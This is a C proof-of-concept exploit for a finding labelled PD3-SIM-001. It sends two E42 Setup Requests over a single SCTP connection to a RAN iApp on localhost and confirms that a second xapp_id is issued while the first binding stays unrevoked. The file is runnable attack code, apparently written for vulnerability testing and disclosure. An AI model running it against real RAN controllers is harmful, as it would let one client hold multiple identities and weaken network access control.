/* PoC: Identity Multiplication via Duplicate E42 Setup (PD3-SIM-001)
 *
 * Sends two E42 Setup Requests on a SINGLE SCTP connection to demonstrate
 * that the iApp mints a new xapp_id each time without revoking the prior
 * binding — one connection accrues multiple principal identities.
 */
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <arpa/inet.h>
#include <sys/socket.h>
#include <netinet/sctp.h>
#include <errno.h>

#include "E2AP-PDU.h"
#include "InitiatingMessage.h"
#include "SuccessfulOutcome.h"
#include "ProtocolIE-Field.h"
#include "RANfunction-Item.h"
#include "E42setupRequest.h"
#include "E42setupResponse.h"
#include "XAPP-ID.h"

#define TARGET_IP   "127.0.0.1"
#define TARGET_PORT 36422
#define E2AP_PPID   18

static int sctp_fd = -1;

static int sctp_connect_e42(void)
{
    struct sockaddr_in addr;
    sctp_fd = socket(AF_INET, SOCK_STREAM, IPPROTO_SCTP);
    if (sctp_fd < 0) { perror("socket"); return -1; }

    memset(&addr, 0, sizeof(addr));
    addr.sin_family = AF_INET;
    addr.sin_port = htons(TARGET_PORT);
    inet_pton(AF_INET, TARGET_IP, &addr.sin_addr);

    if (connect(sctp_fd, (struct sockaddr *)&addr, sizeof(addr)) < 0) {
        perror("connect");
        close(sctp_fd);
        return -1;
    }
    return 0;
}

static int send_e42_setup(void)
{
    E2AP_PDU_t pdu;
    memset(&pdu, 0, sizeof(pdu));
    pdu.present = E2AP_PDU_PR_initiatingMessage;
    pdu.choice.initiatingMessage = calloc(1, sizeof(InitiatingMessage_t));
    InitiatingMessage_t *im = pdu.choice.initiatingMessage;
    im->procedureCode = 14;
    im->criticality = 0;
    im->value.present = InitiatingMessage__value_PR_E42setupRequest;

    E42setupRequest_t *req = &im->value.choice.E42setupRequest;
    E42setupRequestIEs_t *ie_rf = calloc(1, sizeof(*ie_rf));
    ie_rf->id = 10;
    ie_rf->criticality = 0;
    ie_rf->value.present = E42setupRequestIEs__value_PR_RANfunctions_List;

    RANfunction_ItemIEs_t *rf = calloc(1, sizeof(*rf));
    rf->id = 8;
    rf->criticality = 0;
    rf->value.present = RANfunction_ItemIEs__value_PR_RANfunction_Item;
    rf->value.choice.RANfunction_Item.ranFunctionID = 148;
    rf->value.choice.RANfunction_Item.ranFunctionRevision = 0;
    const char *oid = "1.3.6.1.4.1.53148.1.2.2.2";
    rf->value.choice.RANfunction_Item.ranFunctionOID.buf = (uint8_t *)strdup(oid);
    rf->value.choice.RANfunction_Item.ranFunctionOID.size = strlen(oid);
    rf->value.choice.RANfunction_Item.ranFunctionDefinition.buf = calloc(1, 1);
    rf->value.choice.RANfunction_Item.ranFunctionDefinition.buf[0] = 0;
    rf->value.choice.RANfunction_Item.ranFunctionDefinition.size = 1;
    ASN_SEQUENCE_ADD(&ie_rf->value.choice.RANfunctions_List.list, rf);
    ASN_SEQUENCE_ADD(&req->protocolIEs.list, ie_rf);

    uint8_t buf[8192];
    asn_enc_rval_t er = asn_encode_to_buffer(
        NULL, ATS_ALIGNED_BASIC_PER, &asn_DEF_E2AP_PDU, &pdu, buf, sizeof(buf));
    ASN_STRUCT_FREE_CONTENTS_ONLY(asn_DEF_E2AP_PDU, &pdu);
    if (er.encoded < 0) return -1;

    int ret = sctp_sendmsg(sctp_fd, buf, (size_t)er.encoded,
                           NULL, 0, htonl(E2AP_PPID), 0, 0, 0, 0);
    return ret > 0 ? 0 : -1;
}

static long recv_xapp_id(void)
{
    uint8_t rbuf[8192];
    struct sctp_sndrcvinfo sinfo;
    int flags = 0;
    int rlen = sctp_recvmsg(sctp_fd, rbuf, sizeof(rbuf), NULL, NULL, &sinfo, &flags);
    if (rlen <= 0) return -1;

    E2AP_PDU_t *pdu = NULL;
    asn_dec_rval_t rv = asn_decode(NULL, ATS_ALIGNED_BASIC_PER,
                                    &asn_DEF_E2AP_PDU, (void **)&pdu, rbuf, rlen);
    if (rv.code != RC_OK || pdu == NULL) return -1;
    if (pdu->present != E2AP_PDU_PR_successfulOutcome) {
        ASN_STRUCT_FREE(asn_DEF_E2AP_PDU, pdu);
        return -1;
    }
    SuccessfulOutcome_t *so = pdu->choice.successfulOutcome;
    if (so->procedureCode != 14) {
        ASN_STRUCT_FREE(asn_DEF_E2AP_PDU, pdu);
        return -1;
    }
    E42setupResponse_t *resp = &so->value.choice.E42setupResponse;
    long xid = -1;
    for (int i = 0; i < resp->protocolIEs.list.count; i++) {
        E42setupResponseIEs_t *ie = (E42setupResponseIEs_t *)resp->protocolIEs.list.array[i];
        if (ie->id == 62) { xid = ie->value.choice.XAPP_ID; break; }
    }
    ASN_STRUCT_FREE(asn_DEF_E2AP_PDU, pdu);
    return xid;
}

int main(void)
{
    setbuf(stdout, NULL);
    printf("[poc] PD3-SIM-001: Identity Multiplication (dual E42 setup, one connection)\n");

    if (sctp_connect_e42() < 0) return 1;
    printf("[poc] Connected to iApp on port %d.\n", TARGET_PORT);

    /* First E42 Setup */
    printf("[poc] Sending first E42 Setup Request...\n");
    if (send_e42_setup() < 0) { close(sctp_fd); return 1; }
    usleep(2000000);
    long xid1 = recv_xapp_id();
    printf("@@XAPP_ID_1=%ld@@\n", xid1);
    printf("[poc] First setup: xapp_id = %ld\n", xid1);

    /* Second E42 Setup on SAME connection */
    printf("[poc] Sending second E42 Setup Request on SAME connection...\n");
    if (send_e42_setup() < 0) { close(sctp_fd); return 1; }
    usleep(2000000);
    long xid2 = recv_xapp_id();
    printf("@@XAPP_ID_2=%ld@@\n", xid2);
    printf("[poc] Second setup: xapp_id = %ld\n", xid2);

    if (xid1 >= 0 && xid2 >= 0 && xid2 > xid1) {
        printf("[poc] CONFIRMED: xapp_id advanced %ld -> %ld on same connection.\n", xid1, xid2);
        printf("[poc] Prior binding (xapp_id=%ld) NOT revoked — identity multiplication.\n", xid1);
    } else {
        printf("[poc] xid1=%ld, xid2=%ld — unexpected.\n", xid1, xid2);
    }

    close(sctp_fd);
    printf("[poc] Done.\n");
    return 0;
}
